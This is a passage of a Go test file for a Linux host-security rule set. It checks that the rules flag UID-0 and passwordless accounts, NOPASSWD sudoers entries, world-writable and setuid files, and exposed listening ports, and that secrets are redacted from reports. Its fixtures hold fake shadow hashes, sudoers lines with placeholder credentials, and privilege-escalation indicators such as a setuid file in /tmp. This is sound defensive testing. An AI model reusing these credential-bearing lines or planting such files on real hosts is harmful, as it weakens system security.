//go:build linux

package edge

import (
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io/fs"
	"net/netip"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"syscall"
	"testing"

	"picus/internal/edgeproto"
	"picus/internal/hostrules"
)

// The security rules need modes, owners, links and pipes, so their samples are Linux only.

// secHash16 is the first 16 hex digits of the SHA-256 of s: how the rules key a normalized line.
func secHash16(s string) string {
	sum := sha256.Sum256([]byte(s))
	return hex.EncodeToString(sum[:8])
}

func secHostPath(env *secEnv, name string) string {
	return filepath.Join(filepath.FromSlash(env.root), filepath.FromSlash(name))
}

func secChmod(t *testing.T, env *secEnv, name string, mode fs.FileMode) {
	t.Helper()
	if err := os.Chmod(secHostPath(env, name), mode); err != nil {
		t.Fatal(err)
	}
}

// secChown needs root; the samples that use it are skipped elsewhere.
func secChown(t *testing.T, env *secEnv, name string, uid, gid int) {
	t.Helper()
	if os.Geteuid() != 0 {
		t.Skip("changing owners needs root")
	}
	if err := os.Lchown(secHostPath(env, name), uid, gid); err != nil {
		t.Fatal(err)
	}
}

func secSymlink(t *testing.T, env *secEnv, name, target string) {
	t.Helper()
	full := secHostPath(env, name)
	if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(target, full); err != nil {
		t.Fatal(err)
	}
}

// secFIFO puts a named pipe where a file is expected: the rules must refuse it, not block on it.
func secFIFO(t *testing.T, env *secEnv, name string) {
	t.Helper()
	full := secHostPath(env, name)
	if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := syscall.Mkfifo(full, 0o644); err != nil {
		t.Fatal(err)
	}
}

// secExpect checks a check's state, detail and keys (the framework sorts items by key).
func secExpect(t *testing.T, got edgeproto.SecurityCheck, state, detail string, keys ...string) {
	t.Helper()
	if keys == nil {
		keys = []string{}
	}
	slices.Sort(keys)
	if got.State != state || got.Detail != detail || !slices.Equal(secKeys(got), keys) {
		t.Fatalf("got %q %q %q, want %q %q %q\nitems %+v", got.State, got.Detail, secKeys(got), state, detail, keys, got.Items)
	}
}

// secNoSecrets fails when any of the given secrets reached the answer.
func secNoSecrets(t *testing.T, got edgeproto.SecurityCheck, secrets ...string) {
	t.Helper()
	raw, err := json.Marshal(got)
	if err != nil {
		t.Fatal(err)
	}
	for _, secret := range secrets {
		if strings.Contains(string(raw), secret) {
			t.Fatalf("answer carries %q: %s", secret, raw)
		}
	}
}

func secItem(t *testing.T, got edgeproto.SecurityCheck, key string) edgeproto.SecurityItem {
	t.Helper()
	for _, item := range got.Items {
		if item.Key == key {
			return item
		}
	}
	t.Fatalf("no item %q in %q", key, secKeys(got))
	return edgeproto.SecurityItem{}
}

func secJudge(t *testing.T, id, change string, item edgeproto.SecurityItem) string {
	t.Helper()
	rule, ok := hostrules.Lookup(id)
	if !ok {
		t.Fatalf("no rule %s", id)
	}
	level, ok := rule.Judged(change, item)
	if !ok {
		t.Fatalf("%s %s: not a finding", id, change)
	}
	return level
}

// --- accounts ---

// Hashes that must never leave the host.
const (
	secRootHash  = "$6$saltsalt$R00tHashValue"
	secAliceHash = "$y$j9T$alice$AliceHashValue"
)

var secPasswd = "root:x:0:0:root:/root:/bin/bash\n" +
	"toor:x:0:0::/root:/bin/sh\n" +
	"daemon:x:1:1::/usr/sbin:/usr/sbin/nologin\n" +
	"alice:x:1000:1000:Alice:/home/alice:/bin/bash\n" +
	"bob:x:1001:1001::/home/bob:/bin/zsh\n" +
	"svc:x:999:999::/var/lib/svc:/bin/false\n" +
	"guest:x:1002:1002::/home/guest:\n" +
	"broken line\n"

var secShadow = "root:" + secRootHash + ":19000:0:99999:7:::\n" +
	"toor::19000:0:::::\n" +
	"daemon:*:19000:0:99999:7:::\n" +
	"alice:" + secAliceHash + ":19000:0:90:7:::\n" +
	"bob:!$6$locked$BobHashValue:19000:0:99999:7:::\n" +
	"svc::19000:::::\n" +
	"guest:$6$g$GuestHashValue:19000:0::7:::\n" +
	"ghost::19000:::::\n"

func TestSecurityRulesAccounts(t *testing.T) {
	secrets := []string{secRootHash, secAliceHash, "HashValue"}
	full := map[string]string{"/etc/passwd": secPasswd, "/etc/shadow": secShadow}
	clean := map[string]string{
		"/etc/passwd": "root:x:0:0:root:/root:/bin/bash\n",
		"/etc/shadow": "root:" + secRootHash + ":19000:0:90:7:::\n",
	}

	t.Run("uid0", func(t *testing.T) {
		got := secRun(t, secSample(t, full), hostrules.AccountUID0)
		secExpect(t, got, edgeproto.SecurityOK, "", "toor")
		// The password field is masked even though passwd only holds "x".
		if ev := got.Items[0].Evidence; len(ev) != 1 || ev[0] != "/etc/passwd:2: toor:***:0:0" {
			t.Fatalf("evidence %q", ev)
		}
		secNoSecrets(t, got, secrets...)
		secExpect(t, secRun(t, secSample(t, clean), hostrules.AccountUID0), edgeproto.SecurityOK, "")
	})

	t.Run("empty password", func(t *testing.T) {
		// svc has no password but cannot log in; ghost has no passwd entry at all.
		got := secRun(t, secSample(t, full), hostrules.AccountEmptyPassword)
		secExpect(t, got, edgeproto.SecurityOK, "", "toor")
		secNoSecrets(t, got, secrets...)
		secExpect(t, secRun(t, secSample(t, clean), hostrules.AccountEmptyPassword), edgeproto.SecurityOK, "")
	})

	t.Run("login accounts", func(t *testing.T) {
		got := secRun(t, secSample(t, full), hostrules.AccountLoginNew)
		// An empty shell is the system default shell, so guest can log in.
		secExpect(t, got, edgeproto.SecurityOK, "", "alice", "bob", "guest", "root", "toor")
		if fp := secItem(t, got, "alice").Fingerprint; fp != "1000:1000:/home/alice:/bin/bash" {
			t.Fatalf("fingerprint %q", fp)
		}
		secNoSecrets(t, got, secrets...)

		// The comment field is not part of the account's identity; the shell is.
		renamed := map[string]string{"/etc/passwd": strings.Replace(secPasswd, ":Alice:", ":Alice Liddell:", 1)}
		if fp := secItem(t, secRun(t, secSample(t, renamed), hostrules.AccountLoginNew), "alice").Fingerprint; fp != "1000:1000:/home/alice:/bin/bash" {
			t.Fatalf("comment changed the fingerprint: %q", fp)
		}
		reshelled := map[string]string{"/etc/passwd": strings.Replace(secPasswd, "/home/alice:/bin/bash", "/home/alice:/bin/sh", 1)}
		if fp := secItem(t, secRun(t, secSample(t, reshelled), hostrules.AccountLoginNew), "alice").Fingerprint; fp != "1000:1000:/home/alice:/bin/sh" {
			t.Fatalf("shell change not in the fingerprint: %q", fp)
		}
	})

	t.Run("password never expires", func(t *testing.T) {
		// Locked accounts (bob, daemon) and accounts with a maximum age (alice) do not count.
		got := secRun(t, secSample(t, full), hostrules.AccountPasswordNeverExpires)
		secExpect(t, got, edgeproto.SecurityOK, "", "accounts")
		item := got.Items[0]
		if item.Attrs["count"] != "3" || !slices.Equal(item.Evidence, []string{"root", "toor", "guest"}) {
			t.Fatalf("item %+v", item)
		}
		secNoSecrets(t, got, secrets...)
		secExpect(t, secRun(t, secSample(t, clean), hostrules.AccountPasswordNeverExpires), edgeproto.SecurityOK, "")
	})

	t.Run("degraded", func(t *testing.T) {
		passwdOnly := map[string]string{"/etc/passwd": secPasswd}
		shadowOnly := map[string]string{"/etc/shadow": secShadow}
		nothing := map[string]string{"/etc/hostname": "x\n"}
		cases := []struct {
			name, id, state, detail string
			files                   map[string]string
			fifo                    string
		}{
			{"uid0 without passwd", hostrules.AccountUID0, edgeproto.SecurityFailed, "not_found: /etc/passwd", nothing, ""},
			{"login without passwd", hostrules.AccountLoginNew, edgeproto.SecurityFailed, "not_found: /etc/passwd", nothing, ""},
			{"uid0 passwd not a file", hostrules.AccountUID0, edgeproto.SecurityFailed, "permission_denied: /etc/passwd", nothing, "/etc/passwd"},
			// A host without shadow has no local passwords to judge.
			{"empty without shadow", hostrules.AccountEmptyPassword, edgeproto.SecurityNotApplicable, "not_found", passwdOnly, ""},
			{"expiry without shadow", hostrules.AccountPasswordNeverExpires, edgeproto.SecurityNotApplicable, "not_found", passwdOnly, ""},
			{"empty shadow not a file", hostrules.AccountEmptyPassword, edgeproto.SecurityFailed, "permission_denied: /etc/shadow", passwdOnly, "/etc/shadow"},
			// Shadow alone cannot say which accounts can log in.
			{"empty without passwd", hostrules.AccountEmptyPassword, edgeproto.SecurityFailed, "not_found: /etc/passwd", shadowOnly, ""},
		}
		for _, tc := range cases {
			t.Run(tc.name, func(t *testing.T) {
				env := secSample(t, tc.files)
				if tc.fifo != "" {
					secFIFO(t, env, tc.fifo)
				}
				secExpect(t, secRun(t, env, tc.id), tc.state, tc.detail)
			})
		}
	})
}

// --- sudoers ---

const secSudoers = "Defaults\tenv_reset\n" +
	"# comment line\n" +
	"root\tALL=(ALL:ALL)  ALL # trailing\n" +
	"%wheel ALL=(ALL) NOPASSWD: ALL\n" +
	"deploy ALL=(ALL) \\\n" +
	"    /usr/bin/systemctl restart app\n" +
	"ops ALL=(root) NOPASSWD: /usr/bin/mysql --password=hunter2\n" +
	"mixed ALL=(ALL) NOPASSWD: /bin/ls, PASSWD: ALL\n" +
	"#includedir /etc/sudoers.d\n"

func TestSecurityRulesSudoers(t *testing.T) {
	files := map[string]string{
		"/etc/sudoers":                 secSudoers,
		"/etc/sudoers.d/90-ci":         "ci ALL=(ALL) NOPASSWD:ALL\n",
		"/etc/sudoers.d/README.rpmnew": "skipped ALL=(ALL) NOPASSWD: ALL\n",
		"/etc/sudoers.d/90-ci~":        "skipped ALL=(ALL) NOPASSWD: ALL\n",
	}
	main := func(line string) string { return "/etc/sudoers#" + secHash16(line) }
	ci := "/etc/sudoers.d/90-ci#" + secHash16("ci ALL=(ALL) NOPASSWD:ALL")

	t.Run("rules", func(t *testing.T) {
		got := secRun(t, secSample(t, files), hostrules.SudoersRules)
		// Comments go, whitespace collapses, continuations join, include directives stay; files
		// with a dot or a trailing tilde are skipped like sudo does.
		secExpect(t, got, edgeproto.SecurityOK, "",
			main("Defaults env_reset"),
			main("root ALL=(ALL:ALL) ALL"),
			main("%wheel ALL=(ALL) NOPASSWD: ALL"),
			main("deploy ALL=(ALL) /usr/bin/systemctl restart app"),
			main("ops ALL=(root) NOPASSWD: /usr/bin/mysql --password=hunter2"),
			main("mixed ALL=(ALL) NOPASSWD: /bin/ls, PASSWD: ALL"),
			main("#includedir /etc/sudoers.d"),
			ci)
		// A continued rule is cited at its first line.
		if ev := secItem(t, got, main("deploy ALL=(ALL) /usr/bin/systemctl restart app")).Evidence; len(ev) != 1 || !strings.HasPrefix(ev[0], "/etc/sudoers:5: ") {
			t.Fatalf("evidence %q", ev)
		}
		secNoSecrets(t, got, "hunter2")

		// Reformatting a rule keeps its key; changing it does not.
		spaced := map[string]string{"/etc/sudoers": "root   ALL=(ALL:ALL)\tALL\n"}
		secExpect(t, secRun(t, secSample(t, spaced), hostrules.SudoersRules), edgeproto.SecurityOK, "", main("root ALL=(ALL:ALL) ALL"))
		changed := map[string]string{"/etc/sudoers": "root ALL=(ALL) ALL\n"}
		if keys := secKeys(secRun(t, secSample(t, changed), hostrules.SudoersRules)); slices.Contains(keys, main("root ALL=(ALL:ALL) ALL")) {
			t.Fatalf("changed rule kept its key: %q", keys)
		}
		secExpect(t, secRun(t, secSample(t, map[string]string{"/etc/sudoers": "# nothing\n\n"}), hostrules.SudoersRules), edgeproto.SecurityOK, "")
	})

	t.Run("nopasswd", func(t *testing.T) {
		// ops is limited to one command; mixed needs a password again for ALL.
		got := secRun(t, secSample(t, files), hostrules.SudoersNOPASSWD)
		secExpect(t, got, edgeproto.SecurityOK, "", main("%wheel ALL=(ALL) NOPASSWD: ALL"), ci)
		secNoSecrets(t, got, "hunter2")
		clean := map[string]string{"/etc/sudoers": "root ALL=(ALL:ALL) ALL\nops ALL=(root) NOPASSWD: /usr/bin/systemctl restart app\n"}
		secExpect(t, secRun(t, secSample(t, clean), hostrules.SudoersNOPASSWD), edgeproto.SecurityOK, "")
	})

	t.Run("credentials in commands", func(t *testing.T) {
		got := secRun(t, secSample(t, map[string]string{"/etc/sudoers": "" +
			"ops ALL=(root) NOPASSWD: /usr/bin/curl -u ops:s3cretPass https://example.test/a\n" +
			"ci ALL=(root) NOPASSWD: /usr/bin/curl -H \"Authorization: Bearer tok3nValue\" https://example.test/b\n"}), hostrules.SudoersRules)
		if len(got.Items) != 2 {
			t.Fatalf("items %+v", got.Items)
		}
		evidence := got.Items[0].Evidence[0] + "\n" + got.Items[1].Evidence[0]
		if !strings.Contains(evidence, "-u ops:*** ") || !strings.Contains(evidence, `"Authorization: ***"`) {
			t.Fatalf("evidence %q", evidence)
		}
		secNoSecrets(t, got, "s3cretPass", "tok3nValue")
	})

	t.Run("quoted password keeps its quotes", func(t *testing.T) {
		// The redactor keeps the quotes around a value it replaces, so the line still reads as written.
		got := secRun(t, secSample(t, map[string]string{"/etc/sudoers": "ops ALL=(root) NOPASSWD: /usr/bin/curl -u ops:'s3cretPass' https://example.test/a\n"}), hostrules.SudoersRules)
		secNoSecrets(t, got, "s3cretPass")
		if ev := got.Items[0].Evidence[0]; !strings.Contains(ev, "-u ops:'***' https://example.test/a") {
			t.Fatalf("evidence %q", ev)
		}
	})

	t.Run("degraded", func(t *testing.T) {
		for _, id := range []string{hostrules.SudoersRules, hostrules.SudoersNOPASSWD} {
			// No sudo on the host.
			secExpect(t, secRun(t, secSample(t, map[string]string{"/etc/hostname": "x\n"}), id), edgeproto.SecurityNotApplicable, "not_found")

			// One unreadable drop-in: the rest is still reported.
			env := secSample(t, map[string]string{"/etc/sudoers": "%wheel ALL=(ALL) NOPASSWD: ALL\n"})
			secFIFO(t, env, "/etc/sudoers.d/pipe")
			secExpect(t, secRun(t, env, id), edgeproto.SecurityDegraded, "permission_denied: /etc/sudoers.d/pipe", main("%wheel ALL=(ALL) NOPASSWD: ALL"))

			// Nothing readable at all.
			env = secSample(t, map[string]string{"/etc/hostname": "x\n"})
			secFIFO(t, env, "/etc/sudoers")
			secExpect(t, secRun(t, env, id), edgeproto.SecurityFailed, "permission_denied: /etc/sudoers")
		}
	})
}

// --- file permissions ---

func TestSecurityRulesSensitiveFilePermissions(t *testing.T) {
	files := map[string]string{
		"/etc/passwd":          "root:x:0:0:root:/root:/bin/bash\n",
		"/etc/group":           "root:x:0:\n",
		"/etc/shadow":          "root:" + secRootHash + ":19000:0:90:7:::\n",
		"/etc/gshadow":         "root:::\n",
		"/etc/sudoers":         "root ALL=(ALL:ALL) ALL\n",
		"/etc/ssh/sshd_config": "PermitRootLogin no\n",
	}
	safe := map[string]fs.FileMode{
		"/etc/passwd": 0o644, "/etc/group": 0o644, "/etc/shadow": 0o640,
		"/etc/gshadow": 0o000, "/etc/sudoers": 0o440, "/etc/ssh/sshd_config": 0o600,
	}
	cases := []struct {
		name    string
		mode    map[string]fs.FileMode
		owner   string // a file to hand to uid/gid 1000
		want    []string
		summary string // of the first key
	}{
		{name: "defaults", want: nil},
		{name: "passwd writable", mode: map[string]fs.FileMode{"/etc/passwd": 0o666}, want: []string{"/etc/passwd"}, summary: "/etc/passwd 0666 0:0"},
		// Shadow files must not even be readable by others.
		{name: "shadow readable", mode: map[string]fs.FileMode{"/etc/shadow": 0o644}, want: []string{"/etc/shadow"}, summary: "/etc/shadow 0644 0:0"},
		{name: "gshadow writable", mode: map[string]fs.FileMode{"/etc/gshadow": 0o602}, want: []string{"/etc/gshadow"}},
		{name: "sshd_config writable", mode: map[string]fs.FileMode{"/etc/ssh/sshd_config": 0o646}, want: []string{"/etc/ssh/sshd_config"}},
		// Others may read sudoers and passwd; only writing counts there.
		{name: "readable sudoers", mode: map[string]fs.FileMode{"/etc/sudoers": 0o444}, want: nil},
		{name: "group not root's", owner: "/etc/group", want: []string{"/etc/group"}, summary: "/etc/group 0644 1000:1000"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			env := secSample(t, files)
			for name, mode := range safe {
				secChmod(t, env, name, mode)
			}
			for name, mode := range tc.mode {
				secChmod(t, env, name, mode)
			}
			if tc.owner != "" {
				secChown(t, env, tc.owner, 1000, 1000)
			}
			got := secRun(t, env, hostrules.SensitiveFilePermissions)
			secExpect(t, got, edgeproto.SecurityOK, "", tc.want...)
			if tc.summary != "" && got.Items[0].Summary != tc.summary {
				t.Fatalf("summary %q, want %q", got.Items[0].Summary, tc.summary)
			}
			secNoSecrets(t, got, secRootHash, "HashValue")
		})
	}
	t.Run("missing files are skipped", func(t *testing.T) {
		secExpect(t, secRun(t, secSample(t, map[string]string{"/etc/hostname": "x\n"}), hostrules.SensitiveFilePermissions), edgeproto.SecurityOK, "")
	})
	t.Run("unresolvable file", func(t *testing.T) {
		// A link loop cannot be judged; with nothing else checked the whole check fails.
		env := secSample(t, map[string]string{"/etc/hostname": "x\n"})
		secSymlink(t, env, "/etc/passwd", "/etc/passwd")
		secExpect(t, secRun(t, env, hostrules.SensitiveFilePermissions), edgeproto.SecurityFailed, "permission_denied: /etc/passwd")
	})
}

func TestSecurityRulesWorldWritableSystemFiles(t *testing.T) {
	files := map[string]string{
		"/etc/hosts":                    "127.0.0.1 localhost\n",
		"/etc/evil.conf":                "x\n",
		"/etc/opendir/.keep":            "",
		"/etc/sticky/.keep":             "",
		"/etc/systemd/system/x.service": "[Service]\n",
		"/usr/bin/tool":                 "#!/bin/sh\n",
		"/usr/bin/ok":                   "#!/bin/sh\n",
	}
	prepare := func(t *testing.T, env *secEnv) {
		secChmod(t, env, "/etc/hosts", 0o644)
		secChmod(t, env, "/etc/evil.conf", 0o666)
		secChmod(t, env, "/etc/opendir", 0o777)
		secChmod(t, env, "/etc/sticky", 0o777|fs.ModeSticky)
		secChmod(t, env, "/etc/systemd/system/x.service", 0o666)
		secChmod(t, env, "/usr/bin/tool", 0o757)
		secChmod(t, env, "/usr/bin/ok", 0o755)
		// A link's own mode is meaningless; its target is judged where it lives.
		secSymlink(t, env, "/usr/bin/link", "/etc/evil.conf")
	}

	t.Run("hit", func(t *testing.T) {
		env := secSample(t, files)
		prepare(t, env)
		got := secRun(t, env, hostrules.WorldWritableSystemFiles)
		// /etc/systemd/system is both inside /etc and a root of its own: one item, not two.
		secExpect(t, got, edgeproto.SecurityOK, "", "/etc/evil.conf", "/etc/opendir", "/etc/systemd/system/x.service", "/usr/bin/tool")
		if s := secItem(t, got, "/etc/evil.conf").Summary; s != "/etc/evil.conf 0666" {
			t.Fatalf("summary %q", s)
		}
	})
	t.Run("clean", func(t *testing.T) {
		env := secSample(t, map[string]string{"/etc/hosts": "x\n", "/usr/bin/ok": "x\n"})
		secChmod(t, env, "/etc/hosts", 0o644)
		secChmod(t, env, "/usr/bin/ok", 0o755)
		secExpect(t, secRun(t, env, hostrules.WorldWritableSystemFiles), edgeproto.SecurityOK, "")
		secExpect(t, secRun(t, secSample(t, map[string]string{"/var/x": ""}), hostrules.WorldWritableSystemFiles), edgeproto.SecurityOK, "")
	})
	t.Run("depth limit", func(t *testing.T) {
		// Six levels below a root is as deep as the walk goes. Stopping there is the rule's scope,
		// not a partial read: only the entry budget makes a walk truncated.
		env := secSample(t, map[string]string{"/etc/1/2/3/4/5/seen.conf": "x\n", "/etc/1/2/3/4/5/6/hidden.conf": "x\n"})
		secChmod(t, env, "/etc/1/2/3/4/5/seen.conf", 0o666)
		secChmod(t, env, "/etc/1/2/3/4/5/6/hidden.conf", 0o666)
		got := secRun(t, env, hostrules.WorldWritableSystemFiles)
		secExpect(t, got, edgeproto.SecurityOK, "", "/etc/1/2/3/4/5/seen.conf")
		if got.Truncated {
			t.Fatal("the depth limit marked the walk truncated")
		}
	})
}

func TestSecurityRulesSUIDFiles(t *testing.T) {
	files := map[string]string{
		"/usr/bin/su":                 "x",
		"/usr/bin/ls":                 "x",
		"/usr/sbin/unix_chkpwd":       "x",
		"/usr/lib/helper/dbus-launch": "x",
		"/usr/lib/sgiddir/.keep":      "",
		"/tmp/.x":                     "x",
		"/dev/shm/y":                  "x",
	}
	prepare := func(t *testing.T, env *secEnv) {
		secChmod(t, env, "/usr/bin/su", 0o755|fs.ModeSetuid)
		secChmod(t, env, "/usr/bin/ls", 0o755)
		secChmod(t, env, "/usr/sbin/unix_chkpwd", 0o755|fs.ModeSetgid)
		secChmod(t, env, "/usr/lib/helper/dbus-launch", 0o750|fs.ModeSetuid)
		// A setgid directory is how shared directories work, not an escalation.
		secChmod(t, env, "/usr/lib/sgiddir", 0o755|fs.ModeSetgid)
		secChmod(t, env, "/tmp/.x", 0o755|fs.ModeSetuid)
		secChmod(t, env, "/dev/shm/y", 0o755|fs.ModeSetuid|fs.ModeSetgid)
		// usrmerge: /bin is /usr/bin and must not be walked twice.
		secSymlink(t, env, "/bin", "usr/bin")
	}

	t.Run("hit", func(t *testing.T) {
		env := secSample(t, files)
		prepare(t, env)
		got := secRun(t, env, hostrules.SUIDFilesNew)
		secExpect(t, got, edgeproto.SecurityOK, "", "/dev/shm/y", "/tmp/.x", "/usr/bin/su", "/usr/lib/helper/dbus-launch", "/usr/sbin/unix_chkpwd")
		for key, fp := range map[string]string{"/usr/bin/su": "0:0:4755", "/usr/sbin/unix_chkpwd": "0:0:2755", "/dev/shm/y": "0:0:6755", "/usr/lib/helper/dbus-launch": "0:0:4750"} {
			if got := secItem(t, got, key).Fingerprint; got != fp {
				t.Fatalf("%s fingerprint %q, want %q", key, got, fp)
			}
		}
		if secItem(t, got, "/tmp/.x").Attrs["temp"] != "true" || secItem(t, got, "/dev/shm/y").Attrs["temp"] != "true" || secItem(t, got, "/usr/bin/su").Attrs["temp"] != "" {
			t.Fatalf("temp attrs: %+v", got.Items)
		}
		// A new setuid file in a temporary directory is the classic planted shell.
		for _, c := range []struct{ key, change, level string }{
			{"/tmp/.x", hostrules.ChangeNew, hostrules.Critical},
			{"/usr/bin/su", hostrules.ChangeNew, hostrules.High},
			{"/usr/bin/su", hostrules.ChangeChanged, hostrules.Medium},
		} {
			if level := secJudge(t, hostrules.SUIDFilesNew, c.change, secItem(t, got, c.key)); level != c.level {
				t.Fatalf("%s %s: level %q, want %q", c.key, c.change, level, c.level)
			}
		}
	})
	t.Run("fingerprint follows mode and owner", func(t *testing.T) {
		env := secSample(t, map[string]string{"/usr/bin/su": "x"})
		secChmod(t, env, "/usr/bin/su", 0o755|fs.ModeSetuid)
		first := secItem(t, secRun(t, env, hostrules.SUIDFilesNew), "/usr/bin/su").Fingerprint
		if again := secItem(t, secRun(t, env, hostrules.SUIDFilesNew), "/usr/bin/su").Fingerprint; again != first {
			t.Fatalf("unstable fingerprint %q then %q", first, again)
		}
		secChmod(t, env, "/usr/bin/su", 0o755|fs.ModeSetuid|fs.ModeSetgid)
		if fp := secItem(t, secRun(t, env, hostrules.SUIDFilesNew), "/usr/bin/su").Fingerprint; fp != "0:0:6755" {
			t.Fatalf("mode change: %q", fp)
		}
		secChown(t, env, "/usr/bin/su", 1000, 0)
		secChmod(t, env, "/usr/bin/su", 0o755|fs.ModeSetuid) // chown clears the setuid bit
		if fp := secItem(t, secRun(t, env, hostrules.SUIDFilesNew), "/usr/bin/su").Fingerprint; fp != "1000:0:4755" {
			t.Fatalf("owner change: %q", fp)
		}
	})
	t.Run("clean", func(t *testing.T) {
		env := secSample(t, map[string]string{"/usr/bin/ls": "x"})
		secChmod(t, env, "/usr/bin/ls", 0o755)
		secExpect(t, secRun(t, env, hostrules.SUIDFilesNew), edgeproto.SecurityOK, "")
		secExpect(t, secRun(t, secSample(t, map[string]string{"/etc/hostname": "x"}), hostrules.SUIDFilesNew), edgeproto.SecurityOK, "")
	})
	t.Run("depth limit", func(t *testing.T) {
		// The walk goes 32 levels below a root and stops there quietly, as world_writable does at 6.
		dir := "/usr/lib"
		for i := 1; i <= 31; i++ {
			dir += fmt.Sprintf("/d%d", i)
		}
		env := secSample(t, map[string]string{dir + "/seen": "x", dir + "/d32/hidden": "x"})
		secChmod(t, env, dir+"/seen", 0o755|fs.ModeSetuid)
		secChmod(t, env, dir+"/d32/hidden", 0o755|fs.ModeSetuid)
		got := secRun(t, env, hostrules.SUIDFilesNew)
		secExpect(t, got, edgeproto.SecurityOK, "", dir+"/seen")
		if got.Truncated {
			t.Fatal("the depth limit marked the walk truncated")
		}
	})
	t.Run("unresolvable root", func(t *testing.T) {
		env := secSample(t, map[string]string{"/usr/sbin/ok": "x"})
		secSymlink(t, env, "/usr/bin", "/usr/bin")
		secExpect(t, secRun(t, env, hostrules.SUIDFilesNew), edgeproto.SecurityDegraded, "permission_denied: /usr/bin")
	})
}

// --- network ---

// secProcAddr writes an address the way /proc/net/tcp{,6} does: each 32-bit word little-endian.
func secProcAddr(addrPort string) string {
	ap := netip.MustParseAddrPort(addrPort)
	raw := ap.Addr().AsSlice()
	for w := 0; w < len(raw); w += 4 {
		raw[w], raw[w+1], raw[w+2], raw[w+3] = raw[w+3], raw[w+2], raw[w+1], raw[w]
	}
	return strings.ToUpper(hex.EncodeToString(raw)) + fmt.Sprintf(":%04X", ap.Port())
}

type secTCPRow struct {
	local, remote string // remote empty for a listener
	inode         string
}

// secTCPTable is a /proc/net/tcp or tcp6 table; rows with no remote are listeners.
func secTCPTable(rows ...secTCPRow) string {
	var b strings.Builder
	b.WriteString("  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n")
	for i, row := range rows {
		state, remote := "0A", row.remote
		if remote == "" {
			remote = "0.0.0.0:0"
			if strings.HasPrefix(row.local, "[") {
				remote = "[::]:0"
			}
		} else {
			state = "01"
		}
		fmt.Fprintf(&b, "%4d: %s %s %s 00000000:00000000 00:00000000 00000000     0        0 %s 1 0000000000000000 100 0 0 10 0\n",
			i, secProcAddr(row.local), secProcAddr(remote), state, row.inode)
	}
	return b.String()
}

// secAddProc adds a process to a sample /proc. PIDs in tests are high so they never meet the test
// binary's own PID, which the scan leaves out.
func secAddProc(files map[string]string, pid int, comm string, args ...string) {
	dir := fmt.Sprintf("/proc/%d/", pid)
	files[dir+"stat"] = fmt.Sprintf("%d (%s) S 1 %d %d 0 -1 4194304 0 0 0 0 0 0 0 0 20 0 1 0 100 0 0 0\n", pid, comm, pid, pid)
	files[dir+"status"] = "Name:\t" + comm + "\nUid:\t0\t0\t0\t0\n"
	files[dir+"comm"] = comm + "\n"
	if len(args) == 0 {
		args = []string{comm}
	}
	files[dir+"cmdline"] = strings.Join(args, "\x00") + "\x00"
}

// secHoldSocket gives a sample process an fd on a socket inode.
func secHoldSocket(t *testing.T, env *secEnv, pid int, fd int, inode string) {
	t.Helper()
	secSymlink(t, env, fmt.Sprintf("/proc/%d/fd/%d", pid, fd), "socket:["+inode+"]")
}

func TestSecurityRulesListenPorts(t *testing.T) {
	sample := func(t *testing.T, sshdPID int, javaComm string) *secEnv {
		files := map[string]string{
			"/proc/1/net/tcp": secTCPTable(
				secTCPRow{local: "0.0.0.0:22", inode: "1001"},
				secTCPRow{local: "127.0.0.1:631", inode: "1004"},
				secTCPRow{local: "10.0.0.5:8080", inode: "1003"},
				secTCPRow{local: "10.0.0.5:22", remote: "10.0.0.9:50000", inode: "1005"},
			),
			"/proc/1/net/tcp6": secTCPTable(
				secTCPRow{local: "[::]:22", inode: "1002"},
				secTCPRow{local: "[::1]:25", inode: "1006"},
			),
		}
		secAddProc(files, sshdPID, "sshd")
		secAddProc(files, 30002, javaComm)
		env := secSample(t, files)
		secHoldSocket(t, env, sshdPID, 3, "1001")
		secHoldSocket(t, env, sshdPID, 4, "1002")
		secHoldSocket(t, env, 30002, 7, "1003")
		return env
	}

	t.Run("hit", func(t *testing.T) {
		got := secRun(t, sample(t, 30001, "java"), hostrules.ListenPortsNew)
		// Loopback listeners and connections are not exposure; IPv4 and IPv6 on one port are one item.
		secExpect(t, got, edgeproto.SecurityOK, "", "tcp/22", "tcp/8080")
		ssh := secItem(t, got, "tcp/22")
		if ssh.Fingerprint != "sshd" || ssh.Attrs["process"] != "sshd" || ssh.Attrs["addresses"] != "0.0.0.0, ::" || ssh.Attrs["count"] != "1" {
			t.Fatalf("tcp/22 %+v", ssh)
		}
		if len(ssh.Evidence) != 1 || ssh.Evidence[0] != "pid=30001 uid=0 comm=sshd" {
			t.Fatalf("evidence %q", ssh.Evidence)
		}
		if a := secItem(t, got, "tcp/8080").Attrs; a["process"] != "java" || a["addresses"] != "10.0.0.5" {
			t.Fatalf("tcp/8080 attrs %v", a)
		}
		for _, c := range []struct{ change, level string }{{hostrules.ChangeNew, hostrules.Medium}, {hostrules.ChangeChanged, hostrules.Low}} {
			if level := secJudge(t, hostrules.ListenPortsNew, c.change, ssh); level != c.level {
				t.Fatalf("%s: level %q, want %q", c.change, level, c.level)
			}
		}
	})
	t.Run("fingerprint", func(t *testing.T) {
		before := secRun(t, sample(t, 30001, "java"), hostrules.ListenPortsNew)
		// A restart under a new PID is the same listener; another program on the port is not.
		after := secRun(t, sample(t, 30003, "python3"), hostrules.ListenPortsNew)
		if secItem(t, before, "tcp/22").Fingerprint != secItem(t, after, "tcp/22").Fingerprint {
			t.Fatalf("pid changed the fingerprint: %+v %+v", before.Items, after.Items)
		}
		if fp := secItem(t, after, "tcp/8080").Fingerprint; fp != "python3" || fp == secItem(t, before, "tcp/8080").Fingerprint {
			t.Fatalf("owner change not in the fingerprint: %q", fp)
		}
	})
	t.Run("owner unknown", func(t *testing.T) {
		env := secSample(t, map[string]string{"/proc/net/tcp": secTCPTable(secTCPRow{local: "0.0.0.0:9000", inode: "77"})})
		// An owner that cannot be named is "?", which the platform does not compare, so a listener
		// whose process is briefly unreadable is not reported as changed.
		got := secRun(t, env, hostrules.ListenPortsNew)
		secExpect(t, got, edgeproto.SecurityOK, "", "tcp/9000")
		if item := got.Items[0]; item.Fingerprint != "?" || item.Attrs["process"] != "" {
			t.Fatalf("item %+v", item)
		}
	})
	t.Run("partial tables", func(t *testing.T) {
